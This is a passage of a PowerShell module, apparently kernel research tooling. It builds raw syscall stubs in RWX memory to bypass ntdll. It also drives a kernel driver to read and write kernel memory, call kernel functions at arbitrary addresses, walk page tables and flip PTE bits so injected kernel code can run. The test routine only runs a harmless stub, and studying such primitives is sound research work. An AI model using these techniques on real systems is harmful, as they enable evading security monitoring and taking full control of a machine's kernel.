        }
        finally {
            if ($hr -ne 0 -and $us -ne [IntPtr]::Zero) {
                $ntApi::RtlFreeUnicodeString($us)
            }
            Release-IntPtr -handle $us -Method NtHandle
            Release-IntPtr -handle $strPtr -Method NtHandle
        }
    }
    if ($base -eq [IntPtr]::Zero) {
        throw "DLL '$Dll' not loaded."
    }

    if ($Sub -ge 0) {
        $offset = $Sub - $ImageBase
        if ($offset -lt 0) {
            throw "Sub address (0x$($Sub.ToString('X'))) is below ImageBase (0x$($ImageBase.ToString('X')))."
        }
        $p = [IntPtr]($base.ToInt64() + $offset)
    } elseif ($Rva -ge 0) {
        $p = [IntPtr]($base.ToInt64() + $Rva)
    } else {
        # LdrGetProcedureAddress - ANSI_STRING
        $fp = [IntPtr]::Zero; $as = [IntPtr]::Zero
        try {
            $fb = [Text.Encoding]::ASCII.GetBytes($Function)
            $fp = [Marshal]::AllocHGlobal($fb.Length+1); [Marshal]::Copy($fb,0,$fp,$fb.Length); [Marshal]::WriteByte($fp,$fb.Length,0)
            $as = Set-IntPtr -Size 16 -TypeSize ([Int16],[Int16],[Int32],[Int64]) -Values ([Int16]$fb.Length,[Int16]($fb.Length+1),0,$fp.ToInt64())
            $p = [IntPtr]::Zero
            [void]$NTApi::LdrGetProcedureAddress($base,$as,0,[ref]$p)
        }
        finally {
            if ($as -ne [IntPtr]::Zero) { [Marshal]::FreeHGlobal($as) }
            if ($fp -ne [IntPtr]::Zero) { [Marshal]::FreeHGlobal($fp) }
        }
        if ($p -eq [IntPtr]::Zero) {
            $rva = Resolve-SymbolRva -BinaryPath "C:\Windows\System32\$Dll" -FunctionName $Function
            if ($rva -gt 0) { $p = [IntPtr]($base.ToInt64() + $rva) }
            else { throw "Export '$Function' not found in '$Dll', symbol lookup failed." }
        }
    }

    $d = [Marshal]::GetDelegateForFunctionPointer(
        $p, @([NtF0],[NtF1],[NtF2],[NtF3],[NtF4],[NtF5],[NtF6],[NtF7],[NtF8],[NtF9],[NtF10],[NtF11],[NtF12])[$n]
    )

    $r = switch ($n) {
        0  { $d.Invoke() }
        1  { $d.Invoke($Values[0]) }
        2  { $d.Invoke($Values[0],$Values[1]) }
        3  { $d.Invoke($Values[0],$Values[1],$Values[2]) }
        4  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3]) }
        5  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4]) }
        6  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5]) }
        7  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6]) }
        8  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7]) }
        9  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8]) }
        10 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9]) }
        11 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10]) }
        12 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10],$Values[11]) }
    }

    switch ($Return) {
        'Int64' { $r }
        'Int32' { [BitConverter]::ToInt32([BitConverter]::GetBytes([Int64]($r -band 0xFFFFFFFF)), 0) }
        'Int8'  { [Byte]($r -band 0xFF) }
    }
}
function Invoke-Syscall {
    <#
    .SYNOPSIS
        Executes a raw syscall by number, bypassing ntdll stubs entirely.
    .DESCRIPTION
        Builds a minimal x64 syscall stub in executable memory:
            mov r10, rcx
            mov eax, <ID>
            syscall
            ret
        Then invokes it via delegate with the supplied arguments.

        Can resolve the syscall number automatically from the on-disk ntdll
        (via Get-SyscallMap) when given -Name, or accept a raw number
        with -ID. If the function has no syscall stub in ntdll
        (e.g. NtQuerySystemTime), falls back to SSDT lookup via -Handle.
    .PARAMETER Name
        Nt* function name (e.g. 'NtQuerySystemInformation'). The syscall number
        is resolved from the on-disk ntdll export table, with SSDT fallback.
    .PARAMETER ID
        Raw syscall index (decimal). Use when you already know the number or
        the function isn't a standard syscall stub in ntdll.
    .PARAMETER Handle
        Driver handle from Get-DriverHandle. Required for SSDT fallback when
        the function has no syscall stub in ntdll (e.g. NtQuerySystemTime).
        Optional when the function has a valid stub or when using -ID.
    .PARAMETER Values
        Int64[] array of arguments, same convention as Invoke-NtCall.
        Max 12 parameters.
    .PARAMETER Return
        Return type interpretation: Int64 (default), Int32, or Int8.
    .EXAMPLE
        # By function name - auto-resolves syscall number from disk
        Invoke-Syscall -Name NtClose -Values @($handleValue)
    .EXAMPLE
        # Function with no ntdll stub - falls back to SSDT
        $buf = [Marshal]::AllocHGlobal(8)
        Invoke-Syscall -Name NtQuerySystemTime -Handle $hFile -Values @($buf.ToInt64())
        [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($buf))
        [Marshal]::FreeHGlobal($buf)
    .EXAMPLE
        # By raw syscall number
        $buf = [Marshal]::AllocHGlobal(48)
        Invoke-Syscall -ID 0x36 -Values @($buf.ToInt64(), 48, 0, 0)
        [Marshal]::FreeHGlobal($buf)
    #>
    [CmdletBinding(DefaultParameterSetName = 'ByName')]
    param(
        [Parameter(Mandatory, ParameterSetName = 'ByName', Position = 0)]
        [string]$Name,

        [Parameter(Mandatory, ParameterSetName = 'ByNumber', Position = 0)]
        [Int32]$ID,

        [Parameter()]
        [IntPtr]$Handle = [IntPtr]::Zero,

        [Int64[]]$Values = @(),

        [ValidateSet('Int64','Int32','Int8')]
        [string]$Return = 'Int64'
    )

    # --- Resolve syscall number ---
    if ($PSCmdlet.ParameterSetName -eq 'ByName') {
        # Try on-disk stub first
        $map = Get-SyscallMap
        $entry = $map.GetEnumerator() | Where-Object { $_.Value -eq $Name } | Select-Object -First 1
        if ($null -ne $entry) {
            $ID = [Int32]$entry.Key
            Write-Verbose ("Resolved {0} via ntdll map -> syscall 0x{1:X} ({1})" -f $Name, $ID)
        } elseif ($Handle -ne [IntPtr]::Zero) {
            # Fallback: resolve from SSDT via kernel driver
            $ssdtEntry = Resolve-SsdtTable -Handle $Handle | Where-Object { $_.Name -eq $Name } | Select-Object -First 1
            if ($null -ne $ssdtEntry) {
                $ID = [Int32]$ssdtEntry.Index
                Write-Verbose ("Resolved {0} via SSDT fallback -> syscall 0x{1:X} ({1})" -f $Name, $ID)
            }
            else {
                throw "Cannot resolve syscall number for '$Name'. Not found in ntdll map or SSDT."
            }
        } else {
            throw "Cannot resolve syscall number for '$Name'. Not in ntdll map. Pass -Handle for SSDT fallback."
        }
    }

    # --- Ensure delegate types exist ---
    if (-not ([PSTypeName]'SysH').Type) {
        Add-Type @'
using System;
using System.Runtime.InteropServices;
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF0();
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF1(long a);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF2(long a,long b);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF3(long a,long b,long c);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF4(long a,long b,long c,long d);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF5(long a,long b,long c,long d,long e);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF6(long a,long b,long c,long d,long e,long f);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF7(long a,long b,long c,long d,long e,long f,long g);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF8(long a,long b,long c,long d,long e,long f,long g,long h);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF9(long a,long b,long c,long d,long e,long f,long g,long h,long i);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF10(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF11(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j,long k);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long SysF12(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j,long k,long l);
public static class SysH {}
'@
    }

    $n = $Values.Length
    if ($n -gt 12) { throw "Max 12 params, got $n" }

    # --- Build syscall stub in executable memory ---
    #   4C 8B D1          mov r10, rcx
    #   B8 xx xx xx xx    mov eax, <syscall_number>
    #   0F 05             syscall
    #   C3                ret
    # Total: 12 bytes

    $sysBytes = [BitConverter]::GetBytes([Int32]$ID)

    $stubBytes = [byte[]]@(
        0x4C, 0x8B, 0xD1,                                           # mov r10, rcx
        0xB8,                                                       # mov eax, ...
        $sysBytes[0], $sysBytes[1], $sysBytes[2], $sysBytes[3],     # imm32 (little-endian)
        0x0F, 0x05,                                                 # syscall
        0xC3                                                        # ret
    )

    # VirtualAlloc RWX page
    $pStub = $KHNtApi::VirtualAlloc(
        [IntPtr]::Zero,
        [IntPtr]4096,
        0x3000,         # MEM_COMMIT | MEM_RESERVE
        0x40            # PAGE_EXECUTE_READWRITE
    )

    if ($pStub -eq [IntPtr]::Zero) {
        throw "VirtualAlloc failed for syscall stub."
    }

    try {
        [Marshal]::Copy($stubBytes, 0, $pStub, $stubBytes.Length)

        # Build delegate and invoke
        $delType = @([SysF0],[SysF1],[SysF2],[SysF3],[SysF4],[SysF5],
                     [SysF6],[SysF7],[SysF8],[SysF9],[SysF10],[SysF11],[SysF12])[$n]

        $d = [Marshal]::GetDelegateForFunctionPointer($pStub, $delType)

        $r = switch ($n) {
            0  { $d.Invoke() }
            1  { $d.Invoke($Values[0]) }
            2  { $d.Invoke($Values[0],$Values[1]) }
            3  { $d.Invoke($Values[0],$Values[1],$Values[2]) }
            4  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3]) }
            5  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4]) }
            6  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5]) }
            7  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6]) }
            8  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7]) }
            9  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8]) }
            10 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9]) }
            11 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10]) }
            12 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10],$Values[11]) }
        }

        # Format return
        $result = switch ($Return) {
            'Int64' { $r }
            'Int32' { [BitConverter]::ToInt32([BitConverter]::GetBytes([Int64]($r -band 0xFFFFFFFF)), 0) }
            'Int8'  { [Byte]($r -band 0xFF) }
        }

        [PSCustomObject]@{
            Function      = if ($Name) { $Name } else { "Syscall_0x{0:X}" -f $ID }
            ID = "0x{0:X}" -f $ID
            ArgCount      = $n
            NTSTATUS      = "0x{0:X8}" -f ([UInt32]($r -band 0xFFFFFFFF))
            ReturnValue   = $result
        }
    }
    finally {
        # Free the stub
        [void]$KHNtApi::VirtualFree($pStub, [IntPtr]::Zero, 0x8000)  # MEM_RELEASE
    }
}
#endregion
#region Internal
function Read-KernelSafe {
    <#
    .SYNOPSIS
        Reads kernel memory into a managed byte[]. Does NOT free the driver pointer
        (FreeHGlobal corrupts heap on driver-allocated memory  -  small leak is acceptable).
    #>
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VA,
        [Parameter(Mandatory)][Int32]$Size
    )
    if ($VA -eq 0) { return $null }

    $result = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $VA -Size $Size
    if ($null -eq $result -or $result.AllocatedUserPtr -eq [IntPtr]::Zero) { return $null }

    $bytes = New-Object Byte[] $Size
    [Marshal]::Copy($result.AllocatedUserPtr, $bytes, 0, $Size)
    return $bytes
}
function Read-KernelInt64Safe {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VA
    )
    $bytes = Read-KernelSafe -Handle $Handle -VA $VA -Size 8
    if ($null -eq $bytes) { return 0L }
    return [BitConverter]::ToInt64($bytes, 0)
}
function Get-Int64FromBytes {
    param([byte[]]$Bytes, [int]$Offset)
    if ($Offset + 8 -gt $Bytes.Length) { return 0L }
    return [BitConverter]::ToInt64($Bytes, $Offset)
}
function Invoke-VARead {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VA,
        [int]$BlockSize = 8,
        [switch]$AsLong,
        [switch]$AsInt,
        [switch]$AsShort,
        [switch]$AsByte
    )
    Assert-KernelHandle $Handle
    if ($VA -ge 0L) { return $null }

    $readSize = if ($AsLong -or $AsInt -or $AsShort -or $AsByte) { [Math]::Max($BlockSize, 8) } else { $BlockSize }
    if ($readSize -le 0) { return $null }

    $res = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $VA -Size $readSize
    if ($null -eq $res -or -not $res.Status.Success -or $res.AllocatedUserPtr -eq [IntPtr]::Zero) {
        return $null
    }

    try {
        if ($AsLong) {
            return [Int64][Marshal]::ReadInt64($res.AllocatedUserPtr, 0)
        }
        if ($AsInt) {
            return [Int32][Marshal]::ReadInt32($res.AllocatedUserPtr, 0)
        }
        if ($AsShort) {
            return [Int16][Marshal]::ReadInt16($res.AllocatedUserPtr, 0)
        }
        if ($AsByte) {
            return [byte][Marshal]::ReadByte($res.AllocatedUserPtr, 0)
        }
        $bytes = New-Object byte[] $readSize
        [Marshal]::Copy($res.AllocatedUserPtr, $bytes, 0, $readSize)
        return $bytes
    }
    catch {
        return $null
    }
    finally {
        Release-IntPtr -handle $res.AllocatedUserPtr -Method NtHandle
    }
}
#endregion
#region Helpers
# IOCTL_GET_KERNEL_MODULE (0x80C -> 0x222030) | Size: 272 bytes
function Get-KernelModuleInfo {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [string]$ModuleName = "ntoskrnl.exe"
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 272
    try {
        if (-not [string]::IsNullOrEmpty($ModuleName)) {
            $nameBytes = [System.Text.Encoding]::ASCII.GetBytes($ModuleName)
            $copyLen   = [Math]::Min($nameBytes.Length, 255)
            [Marshal]::Copy($nameBytes, 0, $inOutPtr, $copyLen)
        }

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222030 -InOutPtr $inOutPtr -InputSize 272 -OutputSize 272
        [PSCustomObject]@{
            ModuleName = $ModuleName
            ImageBase  = [Int64][Marshal]::ReadInt64($inOutPtr, 256)
            ImageSize  = [Int32][Marshal]::ReadInt32($inOutPtr, 264)
            Status     = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_VA_TO_PA (0x809 -> 0x222024) | Size: 24 bytes
function Convert-VirtualToPhysicalAddress {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VirtualAddress,
        [Int32]$ProcessId = 0,
        [Int32]$LockPage = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int32], [Int32], [Int64], [Int64]) -Values ($ProcessId, $LockPage, $VirtualAddress, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222024 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $pa     = [Int64][Marshal]::ReadInt64($inOutPtr, 16)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            LockPage        = $LockPage
            VirtualAddress  = $VirtualAddress
            PhysicalAddress = $pa
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CALL_KERNEL_VA (0x80D -> 0x222034) | Size: 120 bytes
function Invoke-KernelFunctionAtVa {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$FunctionVA,
        [Int64[]]$Args = @()
    )
    Assert-KernelHandle $Handle
    if ($FunctionVA -eq 0) { throw "FunctionVA cannot be 0." }
    if ($Args.Count -gt 12) { throw "IOCTL_CALL_KERNEL_VA supports at most 12 arguments (received $($Args.Count))." }

    $argCount = if ($Args) { [Int32]$Args.Count } else { 0 }
    $inOutPtr = Set-IntPtr -Size 120

    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $FunctionVA)
        [Marshal]::WriteInt32($inOutPtr, 8,  $argCount)
        [Marshal]::WriteInt32($inOutPtr, 12, 0)

        for ($i = 0; $i -lt 12; $i++) {
            $val = if ($i -lt $argCount) { [Int64]$Args[$i] } else { [Int64]0 }
            [Marshal]::WriteInt64($inOutPtr, 16 + ($i * 8), $val)
        }

        $status  = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222034 -InOutPtr $inOutPtr -InputSize 120 -OutputSize 120
        $callRet = [Int64][Marshal]::ReadInt64($inOutPtr, 112)

        [PSCustomObject]@{
            FunctionVA  = $FunctionVA
            ArgCount    = $argCount
            Args        = $Args
            ReturnValue = $callRet
            Status      = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WALK_PAGE_TABLES (0x80F -> 0x22203C) | Size: 80 bytes
function Resolve-PageTableWalk {
    [CmdletBinding(DefaultParameterSetName = 'Int64')]
    param(
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle,

        [Parameter(Mandatory = $true, ParameterSetName = 'Default', Position = 0)]
        [Int64]$VA = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int32', Position = 0)]
        [Int32]$VA32 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int64', Position = 0)]
        [Int64]$VA64 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'IntPtr', Position = 0)]
        [IntPtr]$VAPtr = 0,

        [Parameter(Mandatory = $false, Position = 1)]
        [ValidateRange(0, [Int32]::MaxValue)]
        [Int32]$ProcessID = 4
    )

    Assert-KernelHandle $Handle

    switch ($PSCmdlet.ParameterSetName) {
        'Int32'  { $VA = [Int64]([Int32]$VA32) }
        'Int64'  { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VA64), 0) }
        'IntPtr' { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VAPtr), 0) }
    }

    $vaInt64  = [BitConverter]::ToInt64([BitConverter]::GetBytes($VA), 0)
    $inOutPtr = Set-IntPtr -Size 80
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $ProcessID)
        [Marshal]::WriteInt64($inOutPtr, 8, $vaInt64)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22203C -InOutPtr $inOutPtr -InputSize 80 -OutputSize 80

        $pageSizeBytes = [Marshal]::ReadInt32($inOutPtr, 4)
        $failedCode    = [Marshal]::ReadInt32($inOutPtr, 72)

        $pageLabel = switch ($pageSizeBytes) {
            0x1000     { "4KB" }
            0x200000   { "2MB" }
            0x40000000 { "1GB" }
            default    { "Unmapped" }
        }

        $failedLabel = switch ($failedCode) {
            1 { "PML4 (Present=0)" }
            2 { "PDPT (Present=0)" }
            3 { "PD (Present=0)" }
            4 { "PT (Present=0)" }
            default { $null }
        }

        [PSCustomObject]@{
            ProcessId       = $ProcessID
            Eprocess        = [Marshal]::ReadInt64($inOutPtr, 16)
            CR3             = [Marshal]::ReadInt64($inOutPtr, 24)
            VirtualAddress  = $VA
            PML4E           = [Marshal]::ReadInt64($inOutPtr, 32)
            PDPTE           = [Marshal]::ReadInt64($inOutPtr, 40)
            PDE             = [Marshal]::ReadInt64($inOutPtr, 48)
            PTE             = [Marshal]::ReadInt64($inOutPtr, 56)
            PageSize        = $pageLabel
            PhysicalAddress = [Marshal]::ReadInt64($inOutPtr, 64)
            FailedLevel     = $failedLabel
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_SET_PAGE_BITS    (0x81D -> 0x222074) | Size: 16 bytes
enum PageAccess {
    Read    = 1
    Write   = 2
    Execute = 3
    RWX     = 4
}
function Get-PageBits {
    param(
        [Parameter(Mandatory = $true)]
        $Handle,

        [Parameter(Mandatory = $true)]
        $VA64,

        [int]$ProcessId = 4
    )

    $Pte = Resolve-PageTableWalk -Handle $Handle -VA64 $VA64 -ProcessId $ProcessId | select -ExpandProperty PTE
    $uPte = [BitConverter]::ToUInt64([BitConverter]::GetBytes([Int64]$Pte), 0)

    [PSCustomObject]@{
        Hex      = [string]::Format('0x{0:X16}', $uPte)
        Present  = (($uPte -band 1L) -ne 0L)
        Writable = (($uPte -band (1L -shl 1)) -ne 0L)
        UserMode = (($uPte -band (1L -shl 2)) -ne 0L)
        PWT      = (($uPte -band (1L -shl 3)) -ne 0L)
        PCD      = (($uPte -band (1L -shl 4)) -ne 0L)
        Accessed = (($uPte -band (1L -shl 5)) -ne 0L)
        Dirty    = (($uPte -band (1L -shl 6)) -ne 0L)
        PAT      = (($uPte -band (1L -shl 7)) -ne 0L)
        Global   = (($uPte -band (1L -shl 8)) -ne 0L)
        NoExec   = (($uPte -band (1L -shl 63)) -ne 0L)
    }
}
function Set-PageBits {
    param(
        [Parameter(Mandatory)] 
        $Handle,
        [Parameter(Mandatory)] 
        [Int64] $VA,
        [Int32] $ProcessId = 4,
        [Parameter(Mandatory)] 
        [PageAccess] $Access,
        [switch] $ThrowOnError
    )

    if ($ProcessId -eq 0) {
        throw [System.ArgumentException]::new("ProcessId cannot be 0; pass 4 for System or a target PID.")
    }

    $ioctl = [UInt32]((0x22 -shl 16) -bor (0x81D -shl 2))
    # struct is now 24 bytes: ProcessId(4) + AccessType(4) + VirtualAddress(8) + PreviousPte(8)
    $size  = 24
    $ptr   = Set-IntPtr -Size $size -TypeSize ([UInt32], [UInt32], [Int64], [UInt64]) -Values ($ProcessId, [UInt32]$Access, $VA, [UInt64]0)

    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle `
            -IoCtrlCode $ioctl -InOutPtr $ptr `
            -InputSize $size -OutputSize $size

        # offset 16 = PreviousPte field (after ProcessId+AccessType+VirtualAddress)
        $prevPte = [UInt64][Marshal]::ReadInt64($ptr, 16)

        [PSCustomObject]@{
            VA          = '0x{0:X16}' -f ([Int64]$VA)
            PreviousPte = '0x{0:X16}' -f $prevPte
            Access      = $Access
            Status      = $status
        }
    }
    catch {
        if ($ThrowOnError) { throw }
        [PSCustomObject]@{
            VA          = '0x{0:X16}' -f ([Int64]$VA)
            PreviousPte = $null
            Access      = $Access
            Status      = [PSCustomObject]@{ Success = $false; NTSTATUS = -1; BytesRet = -1 }
        }
    }
    finally {
        if ($ptr -ne [IntPtr]::Zero) { [Marshal]::FreeHGlobal($ptr) }
    }
}
function Test-PageBits {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Int32]$ReturnValue = 0x1337BEEF,

        [string]$PoolTag = 'tstK',

        [UInt32]$ProcessId = 4,

        [ValidateSet('Independent', 'PoolOrIndependent')]
        [string]$AllocMode = 'Independent',

        [switch]$FlushKernelTb,      # Flushes $allocAddr (not $userVA) if KeFlushSingleTb resolves
        [switch]$Execute,            # Verifies Alloc -> Walk -> Set-PageBits(RW) -> Write -> Readback
        [switch]$RestoreBeforeFree   # Opt-in for lab builds where free tolerates PTE edits
    )

    Assert-KernelHandle -Handle $Handle

    # x64 stub: mov eax, imm32; ret
    $immBytes = [BitConverter]::GetBytes([Int32]$ReturnValue)
    $stub     = [byte[]](@(0xB8) + $immBytes + @(0xC3))

    $allocAddr = 0L
    $allocKind = 'None' # None | Independent | Pool
    $walk      = $null

    $ntMod = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'

    try {
        # 1. Allocate 4KB-capable independent page first
        $allocRva = Resolve-SymbolRva -FunctionName 'MmAllocateIndependentPages'
        if ($ntMod -and [Int64]$ntMod.ImageBase -ne 0L -and $allocRva -and [Int64]$allocRva -ne 0L) {
            $allocFn   = [Int64]$ntMod.ImageBase + [Int64]$allocRva
            $allocRes  = Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $allocFn -Args @([UInt64]0x1000, [UInt32]::MaxValue, [UInt64]0, [UInt32]0)
            $candidate = [Int64]$allocRes.ReturnValue
            if ($candidate -ne 0L) {
                $allocAddr = $candidate
                $allocKind = 'Independent'
            }
        }

        # Optional fallback to pool only if requested
        if ($allocAddr -eq 0L -and $AllocMode -eq 'PoolOrIndependent') {
            $alloc = New-KernelPoolAlloc -Handle $Handle -Size 0x1000 -PoolTag $PoolTag
            if (-not $alloc.Status.Success -or $alloc.KernelAddress -eq 0L) {
                throw "New-KernelPoolAlloc failed (NTSTATUS $($alloc.Status.NTSTATUS))."
            }
            $allocAddr = [Int64]$alloc.KernelAddress
            $allocKind = 'Pool'
        }

        if ($allocAddr -eq 0L) {
            throw "Failed to allocate a kernel VA via MmAllocateIndependentPages."
        }

        # 2. Confirm 4KB page-table walk before touching PTE bits
        $walk = Resolve-PageTableWalk -Handle $Handle -VA64 $allocAddr -ProcessId $ProcessId
        $isLargePde = (($walk.PDE -band 0x80L) -ne 0L)
        if ($null -eq $walk -or $walk.FailedLevel -or $walk.PageSize -ne '4KB' -or $walk.Pde -eq 0 -or $isLargePde) {
            throw ("VA 0x{0:X16} not eligible for 4KB PTE edit (FailedLevel={1}, PageSize={2}, PDE=0x{3:X16})." -f `
                $allocAddr, $walk.FailedLevel, $walk.PageSize, $walk.Pde)
        }

        # 3. RW -> write stub -> optional kernel TLB flush -> readback check
        $ret = Set-PageBits -Handle $Handle -ProcessId $ProcessId -VA $allocAddr -Access ([PageAccess]::Write) -ThrowOnError
        if ($ret.Status -eq $false) {
            throw
        }
        [void](Write-KernelVaMemory -Handle $Handle -TargetVA $allocAddr -Bytes $stub)

        if ($FlushKernelTb -and $ntMod -and [Int64]$ntMod.ImageBase -ne 0L) {
            $flushRva = Resolve-SymbolRva -FunctionName 'KeFlushSingleTb'
            if ($flushRva -and [Int64]$flushRva -ne 0L) {
                [void](Invoke-KernelFunctionAtVa `
                    -Handle $Handle `
                    -FunctionVA ([Int64]$ntMod.ImageBase + [Int64]$flushRva) `
                    -Args @([UInt64]$allocAddr))
            }
        }

        $readBack = Invoke-VARead -Handle $Handle -VA $allocAddr -BlockSize $stub.Length
        $bytesMatch = ($null -ne $readBack) -and ($readBack.Length -eq $stub.Length)
        if ($bytesMatch) {
            for ($i = 0; $i -lt $stub.Length; $i++) {
                if ($readBack[$i] -ne $stub[$i]) { $bytesMatch = $false; break }
            }
        }

        if (-not $bytesMatch) {
            throw "Stub readback mismatch at 0x$($allocAddr.ToString('X16'))."
        }

        if ($Execute) {
            
            # 4. RX -> invoke stub
            $ret = Set-PageBits -Handle $Handle -ProcessId $ProcessId -VA ($allocAddr) -Access ([PageAccess]::Execute) -ThrowOnError
            if ($ret.Status -eq $false) {
                throw
            }

            $callRes = Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $allocAddr -Args @()
            $ret32   = [BitConverter]::ToInt32([BitConverter]::GetBytes([Int64]($callRes.ReturnValue -band 0xFFFFFFFF)), 0)

            return [PSCustomObject]@{
                Stage          = 'Executed'
                AllocKind      = $allocKind
                StubVA         = ('0x{0:X16}' -f $allocAddr)
                PteBeforeWalk  = ('0x{0:X16}' -f $walk.Pte)
                ExpectedInt32  = $ReturnValue
                RawReturnValue = ('0x{0:X16}' -f $callRes.ReturnValue)
                ActualInt32    = $ret32
                Matched        = ($ret32 -eq $ReturnValue)
                Status         = $callRes.Status
            }
        }

        return [PSCustomObject]@{
            Stage         = 'WriteAndVerifyOnly'
            AllocKind     = $allocKind
            StubVA        = ('0x{0:X16}' -f $allocAddr)
            PteBeforeWalk = ('0x{0:X16}' -f $walk.Pte)
            BytesVerified = $true
            ExpectedInt32 = $ReturnValue
            ActualInt32   = $null
            Matched       = $null
        }
    }
    finally {
        if ($allocAddr -ne 0L) {
            if ($RestoreBeforeFree) {
                [void](Set-PageBits -Handle $Handle -ProcessId $ProcessId -VA ([UInt64]$allocAddr) -Access ([PageAccess]::Write))
            }
            if ($allocKind -eq 'Pool') {
                [void](Free-KernelPoolAlloc -Handle $Handle -KernelAddress $allocAddr -PoolTag $PoolTag)
            }
            # Independent pages are intentionally left alone unless you add your build's free RVA.
        }
    }
}

# IOCTL_CPUID (0x817 -> 0x22205C) | Size: 24 bytes
function Invoke-Cpuid {
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [Parameter(Mandatory)]
        [Int32]$FunctionId,
        [Int32]$SubFunctionId = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $FunctionId)
        [Marshal]::WriteInt32($inOutPtr, 4, $SubFunctionId)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22205C -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24

        [PSCustomObject]@{
            FunctionId    = $FunctionId
            SubFunctionId = $SubFunctionId
            EAX           = [Int32][Marshal]::ReadInt32($inOutPtr, 8)
